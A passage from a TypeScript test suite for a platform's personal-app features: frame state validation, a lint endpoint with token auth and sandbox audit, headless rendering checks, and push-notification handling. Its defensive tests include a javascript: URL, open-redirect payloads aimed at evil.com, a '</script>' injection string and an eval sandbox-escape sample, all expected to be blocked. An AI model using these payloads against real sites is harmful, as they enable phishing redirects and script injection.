    const withStateJson = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "stateful-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Stateful</div>; }` },
        stateJSON: JSON.stringify({ filter: "open", count: 7, tag: "</script>" }),
        meta: {
          name: "Stateful",
          capabilities: {
            ai: true,
            storage: true,
            notifications: false,
            shell: false,
            network: { allowAllHttps: false, domains: ["api.github.com"], localNetwork: false },
            fs: { mode: "folders", paths: [{ path: "/work", access: "read" }] },
            secrets: ["GITHUB_TOKEN"],
          },
        },
      },
      userAToken,
    );
    expect(withStateJson.status).toBe(200);
    const frameB = (await withStateJson.json()) as { frameId: string; url: string };
    expect(frameB.frameId).toBe(frameA.frameId);

    // Different state changes frameId
    const diffState = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "stateful-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Stateful</div>; }` },
        state: { filter: "closed" },
      },
      userAToken,
    );
    expect(diffState.status).toBe(200);
    const frameC = (await diffState.json()) as { frameId: string };
    expect(frameC.frameId).not.toBe(frameA.frameId);

    // Invalid or oversized state -> 400
    const badState = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "stateful-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Stateful</div>; }` },
        stateJSON: "{not-json",
      },
      userAToken,
    );
    expect(badState.status).toBe(400);

    const hugeState = await postApps(
      "/api/indirect-code/apps/frame",
      {
        hostId: hostAId,
        appId: "stateful-app",
        files: { "frontend/App.tsx": `export default function App() { return <div>Stateful</div>; }` },
        state: { blob: "x".repeat(70_000) },
      },
      userAToken,
    );
    expect(hugeState.status).toBe(400);
  });
});

/* ---------------- 4. Daemon lint endpoint & Obscura interactive lint ---------------- */

describe("Personal App lint endpoint and Obscura headless verification", () => {
  let obscuraReady = false;

  beforeAll(async () => {
    try {
      await ensureObscuraBrowser();
      obscuraReady = true;
    } catch {
      obscuraReady = false;
    }
  }, 60_000);

  test("POST /api/indirect-code/apps/lint rejects invalid or missing daemon token with 401", async () => {
    const noAuth = await postApps("/api/indirect-code/apps/lint", { files: MULTI_FILE_APP }, null);
    expect(noAuth.status).toBe(401);

    const wrongToken = await postApps("/api/indirect-code/apps/lint", { files: MULTI_FILE_APP }, "dmt_invalid");
    expect(wrongToken.status).toBe(401);

    // User JWT is NOT a daemon token -> 401
    const userJwt = await postApps("/api/indirect-code/apps/lint", { files: MULTI_FILE_APP }, userAToken);
    expect(userJwt.status).toBe(401);
  });

  test("POST /api/indirect-code/apps/lint rejects secondary-file sandbox escape immediately in audit phase", async () => {
    const res = await postApps(
      "/api/indirect-code/apps/lint",
      {
        appId: "evil-lint",
        files: {
          "frontend/App.tsx": `import { bad } from "./lib/evil";\nexport default function App() { return <div>{bad()}</div>; }`,
          "frontend/lib/evil.ts": `export function bad() {\n  return eval("42");\n}`,
        },
      },
      daemonAToken,
    );
    expect(res.status).toBe(200);
    const out = (await res.json()) as any;
    expect(out.ok).toBe(false);
    expect(out.errors[0].phase).toBe("audit");
    expect(out.errors[0].file).toBe("frontend/lib/evil.ts");
    expect(out.errors[0].line).toBe(2);
    expect(out.errors[0].message).toContain('2 |   return eval("42");');
    expect(out.errors[0].message).toContain("^");
  });

  test("multi-file app with indirect/app, CSS, mockRpc, and test passes real Obscura lint", async () => {
    if (!obscuraReady) return;
    const res = await postApps(
      "/api/indirect-code/apps/lint",
      {
        appId: "tasks-app",
        files: MULTI_FILE_APP,
        meta: { name: "Task Manager" },
        mockRpc: {
          "tasks.list": {
            items: [
              { id: "1", title: "Ship Personal Apps", status: "todo" },
              { id: "2", title: "Write security tests", status: "done" },
            ],
          },
        },
        test: `import { doubleCount } from "app";
export function test() {
  if (doubleCount(21) !== 42) throw new Error("doubleCount broken");
}`,
      },
      daemonAToken,
    );
    expect(res.status).toBe(200);
    const out = (await res.json()) as any;
    expect(out.errors).toEqual([]);
    expect(out.ok).toBe(true);
    expect(out.output).toContain("render: ok");
    expect(out.output).toContain("test: ok");
  }, 60_000);

  test("runtime crash in secondary module maps back to exact original file and line in Obscura lint", async () => {
    if (!obscuraReady) return;
    const res = await runAppFrontendLint({
      appId: "crash-app",
      files: {
        "frontend/App.tsx": `import { Broken } from "./components/Broken";
export default function App() {
  return <Broken />;
}`,
        "frontend/components/Broken.tsx": `export function Broken() {
  const label = "ready";
  if (label === "ready") {
    throw new Error("secondary component exploded");
  }
  return <div>{label}</div>;
}`,
      },
    });
    expect(res.ok).toBe(false);
    const renderErr = res.errors.find((e) => e.phase === "render");
    expect(renderErr).toBeTruthy();
    expect(renderErr!.file).toBe("frontend/components/Broken.tsx");
    expect(renderErr!.line).toBe(4);
    expect(renderErr!.message).toContain("secondary component exploded");
    expect(renderErr!.message).toContain('4 |     throw new Error("secondary component exploded");');
  }, 60_000);

  test("entry module re-exporting default (`export { default } from './Main'`) mounts cleanly in Obscura lint", async () => {
    if (!obscuraReady) return;
    const res = await runAppFrontendLint({
      appId: "reexport-app",
      files: {
        "frontend/App.tsx": `export { default } from "./Main";`,
        "frontend/Main.tsx": `import { ConfirmButton } from "indirect/app";
export default function Main() {
  return (
    <div id="reexport-mounted">
      <ConfirmButton onConfirm={() => {}}>Delete item</ConfirmButton>
    </div>
  );
}`,
      },
      test: `export function test() {
  const el = document.getElementById("reexport-mounted");
  if (!el) throw new Error("re-exported entry did not mount");
  if (!el.textContent?.includes("Delete item")) throw new Error("ConfirmButton children did not render");
}`,
    });
    expect(res.errors).toEqual([]);
    expect(res.ok).toBe(true);
    expect(res.output).toContain("render: ok");
    expect(res.output).toContain("test: ok");
  }, 60_000);

  test("POST /api/indirect-code/apps/lint captures PNG screenshot by default, supports theme/viewport, captures post-test state, and runs unmount leak audit when screenshot: false", async () => {
    if (!obscuraReady) return;
    const pngMagic = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
    const interactiveApp: Record<string, string> = {
      "frontend/App.tsx": `import { useEffect, useRef, useState } from "react";
import { AppShell } from "indirect/app";

export default function App() {
  const [nav, setNav] = useState("home");
  const [scene, setScene] = useState("red");
  const canvasRef = useRef<HTMLCanvasElement | null>(null);

  useEffect(() => {
    const c = canvasRef.current;
    if (!c) return;
    const ctx = c.getContext("2d");
    if (!ctx) return;
    ctx.fillStyle = scene === "red" ? "#cc2222" : "#2244dd";
    ctx.fillRect(0, 0, c.width, c.height);
  }, [scene]);

  return (
    <AppShell
      title="Visual Demo"
      nav={[
        { id: "home", label: "Home" },
        { id: "other", label: "Other" },
      ]}
      activeNav={nav}
      onNavChange={setNav}
    >
      {nav === "home" ? (
        <div id="scene-panel" data-scene={scene} style={{ padding: 16 }}>
          <button id="switch-scene" onClick={() => setScene("blue")}>Switch Scene</button>
          <canvas ref={canvasRef} width={320} height={180} style={{ display: "block", marginTop: 12 }} />
        </div>
      ) : (
        <div id="other-tab">Other Tab View</div>
      )}
    </AppShell>
  );
}
`,
    };

    // 1. Default (screenshot: true, dark theme): returns valid PNG + dimensions, stays on initial screen.
    const defaultRes = await postApps(
      "/api/indirect-code/apps/lint",
      { appId: "visual-demo", files: interactiveApp },
      daemonAToken,
    );
    expect(defaultRes.status).toBe(200);
    const defaultOut = (await defaultRes.json()) as any;
    expect(defaultOut.ok).toBe(true);
    expect(defaultOut.errors).toEqual([]);
    expect(defaultOut.theme).toBe("dark");
    expect(typeof defaultOut.screenshotBase64).toBe("string");
    expect(defaultOut.screenshotBase64.length).toBeGreaterThan(200);
    const defaultPng = Buffer.from(defaultOut.screenshotBase64, "base64");
    expect(defaultPng.subarray(0, 8).equals(pngMagic)).toBe(true);
    expect(defaultOut.screenshotWidth).toBeGreaterThanOrEqual(320);
    expect(defaultOut.screenshotHeight).toBeGreaterThanOrEqual(320);

    // 2. Post-test interactive state capture + light theme + explicit mobile viewport.
    //    Also confirms blind .app-nav-item clicking did NOT switch away from the test's interactive screen!
    const testRes = await postApps(
      "/api/indirect-code/apps/lint",
      {
        appId: "visual-demo",
        files: interactiveApp,
        theme: "light",
        viewport: { width: 390, height: 844 },
        test: `export async function test() {
  assert(document.documentElement.getAttribute("data-theme") === "light", "expected light theme");
  const root = document.getElementById("app-root");
  assert(root, "missing #app-root");
  const cs = getComputedStyle(root);
  assert(cs.width === "390px", "expected width 390px, got " + cs.width);
  assert(cs.height === "844px", "expected height 844px, got " + cs.height);
  const btn = document.getElementById("switch-scene");
  assert(btn, "missing switch-scene button");
  btn.click();
  await new Promise((r) => setTimeout(r, 40));
  const panel = document.getElementById("scene-panel");
  assert(panel && panel.getAttribute("data-scene") === "blue", "expected scene to switch to blue");
}`,
      },
      daemonAToken,
    );
    expect(testRes.status).toBe(200);
    const testOut = (await testRes.json()) as any;
    expect(testOut.errors).toEqual([]);
    expect(testOut.ok).toBe(true);
    expect(testOut.theme).toBe("light");
    expect(testOut.output).toContain("test: ok");
    expect(typeof testOut.screenshotBase64).toBe("string");
    const testPng = Buffer.from(testOut.screenshotBase64, "base64");
    expect(testPng.subarray(0, 8).equals(pngMagic)).toBe(true);
    // Light theme + mobile viewport + blue canvas must visibly differ from initial dark screenshot.
    expect(testPng.equals(defaultPng)).toBe(false);

    // 3. Out-of-range viewport clamps cleanly to [320..1920] x [320..1440].
    const clampRes = await postApps(
      "/api/indirect-code/apps/lint",
      {
        appId: "visual-clamp",
        files: { "frontend/App.tsx": `export default function App() { return <div>Clamp</div>; }` },
        viewport: { width: 120, height: 9999 },
        test: `export function test() {
  const cs = getComputedStyle(document.getElementById("app-root")!);
  assert(cs.width === "320px", "expected clamped width 320px, got " + cs.width);
  assert(cs.height === "1440px", "expected clamped height 1440px, got " + cs.height);
}`,
      },
      daemonAToken,
    );
    expect(clampRes.status).toBe(200);
    const clampOut = (await clampRes.json()) as any;
    expect(clampOut.errors).toEqual([]);
    expect(clampOut.ok).toBe(true);

    // 4. screenshot: false omits screenshotBase64 and runs unmount resource-leak audit!
    const leakRes = await postApps(
      "/api/indirect-code/apps/lint",
      {
        appId: "leak-audit",
        screenshot: false,
        files: {
          "frontend/App.tsx": `import { useEffect, useState } from "react";
export default function App() {
  const [n, setN] = useState(0);
  useEffect(() => {
    setInterval(() => setN((v) => v + 1), 1000);
  }, []);
  return <div>Tick {n}</div>;
}`,
        },
      },
      daemonAToken,
    );
    expect(leakRes.status).toBe(200);
    const leakOut = (await leakRes.json()) as any;
    expect(leakOut.ok).toBe(true);
    expect(leakOut.screenshotBase64).toBeUndefined();
    expect(leakOut.screenshotWidth).toBeUndefined();
    expect(leakOut.screenshotHeight).toBeUndefined();
    expect(Array.isArray(leakOut.warnings)).toBe(true);
    expect(leakOut.warnings.some((w: string) => w.includes("resource leak after unmount"))).toBe(true);
  }, 90_000);
});

/* ---------------- 5. Relay app_push_notify Web Push + tab fan-out ---------------- */

describe("relay app_push_notify handling", () => {
  test("triggers Web Push and still fans out app_push_notify to connected browser tabs", () => {
    const sentPushes: Array<{ userId: string; push: AppPushNotification }> = [];
    const clientFrames: string[] = [];
    setRelayAppPushDispatcherForTest(async (userId, push) => {
      sentPushes.push({ userId, push });
    });

    const now = Date.now();
    const fakeDaemonWs = {
      data: {
        type: "daemon",
        hostId: hostAId,
        userId: userAId,
        tokenHash: sha256Hex(daemonAToken),
        revalidateAt: now + 60_000,
      } satisfies WsData,
      send() {},
      close() {},
    } as any;

    const fakeClientWs = {
      data: {
        type: "client",
        userId: userAId,
        jti: userASessionJti,
        family: userASessionFamily,
        accessExpiresAt: now + 60_000,
        expiresAt: now + 60_000,
        revalidateAt: now + 60_000,
      } satisfies WsData,
      send(payload: string) {
        clientFrames.push(payload);
      },
      close() {},
    } as any;

    remoteRelayWsHandlers.open(fakeDaemonWs);
    remoteRelayWsHandlers.open(fakeClientWs);
    clientFrames.length = 0;

    try {
      const frame = JSON.stringify({
        type: "app_push_notify",
        hostId: hostAId,
        appId: "ci-watch",
        appName: "CI Watch",
        title: "Build finished",
        body: "All checks green on main",
        url: "javascript:alert(1)",
      });
      remoteRelayWsHandlers.message(fakeDaemonWs, frame);

      // Connected browser tab STILL receives the raw relay frame
      expect(clientFrames).toEqual([frame]);

      // Web Push fires too, with sanitized display fields and safe deep-link URL
      expect(sentPushes.length).toBe(1);
      expect(sentPushes[0]!.userId).toBe(userAId);
      expect(sentPushes[0]!.push.appId).toBe("ci-watch");
      expect(sentPushes[0]!.push.title).toBe("Build finished");
      expect(sentPushes[0]!.push.body).toBe("All checks green on main");
      expect(sentPushes[0]!.push.url).toBe("/#/code?view=apps&app=ci-watch");
      expect(sentPushes[0]!.push.tag).toStartWith("app-ci-watch-");

      // Open-redirect `/\evil.com` and non-hash URLs are rejected and replaced with the safe deep link
      for (const badUrl of ["/\\evil.com", "//evil.com", "https://evil.com/phish", "/api/auth", "/#/../\\evil.com"]) {
        sentPushes.length = 0;
        remoteRelayWsHandlers.message(
          fakeDaemonWs,
          JSON.stringify({
            type: "app_push_notify",
            hostId: hostAId,
            appId: "ci-watch",
            title: "Redirect test",
            body: "Checking URL validation",
            url: badUrl,
          }),
        );
        expect(sentPushes.length).toBe(1);
        expect(sentPushes[0]!.push.url).toBe("/#/code?view=apps&app=ci-watch");
      }

      // Valid hash deep-link `/#/code?view=apps&app=ci-watch&tab=logs` is preserved
      sentPushes.length = 0;
      remoteRelayWsHandlers.message(
        fakeDaemonWs,
        JSON.stringify({
          type: "app_push_notify",
          hostId: hostAId,
          appId: "ci-watch",
          title: "Deep link",
          body: "Valid route",
          url: "/#/code?view=apps&app=ci-watch&tab=logs",
        }),
      );
      expect(sentPushes.length).toBe(1);
      expect(sentPushes[0]!.push.url).toBe("/#/code?view=apps&app=ci-watch&tab=logs");

      // Relay per-user rate limit caps app_push_notify at 20 pushes/min
      setRelayAppPushDispatcherForTest(async (userId, push) => {
        sentPushes.push({ userId, push });
      });
      sentPushes.length = 0;
      for (let i = 0; i < 25; i++) {
        remoteRelayWsHandlers.message(
          fakeDaemonWs,
          JSON.stringify({
            type: "app_push_notify",
            hostId: hostAId,
            appId: "ci-watch",
            title: `Flood ${i}`,
            body: "x".repeat(5000),
          }),
        );
      }
      expect(sentPushes.length).toBe(20);
      expect(sentPushes[0]!.push.body.length).toBe(400);

      // Large personal app relay payloads are compressed
      expect(shouldCompressRelayEvent({ type: "app_bundle" })).toBe(true);
      expect(shouldCompressRelayEvent({ type: "app_logs_result" })).toBe(true);
    } finally {
      remoteRelayWsHandlers.close(fakeClientWs, 1000, "done");
      remoteRelayWsHandlers.close(fakeDaemonWs, 1000, "done");
      setRelayAppPushDispatcherForTest(null);
    }
  });
});
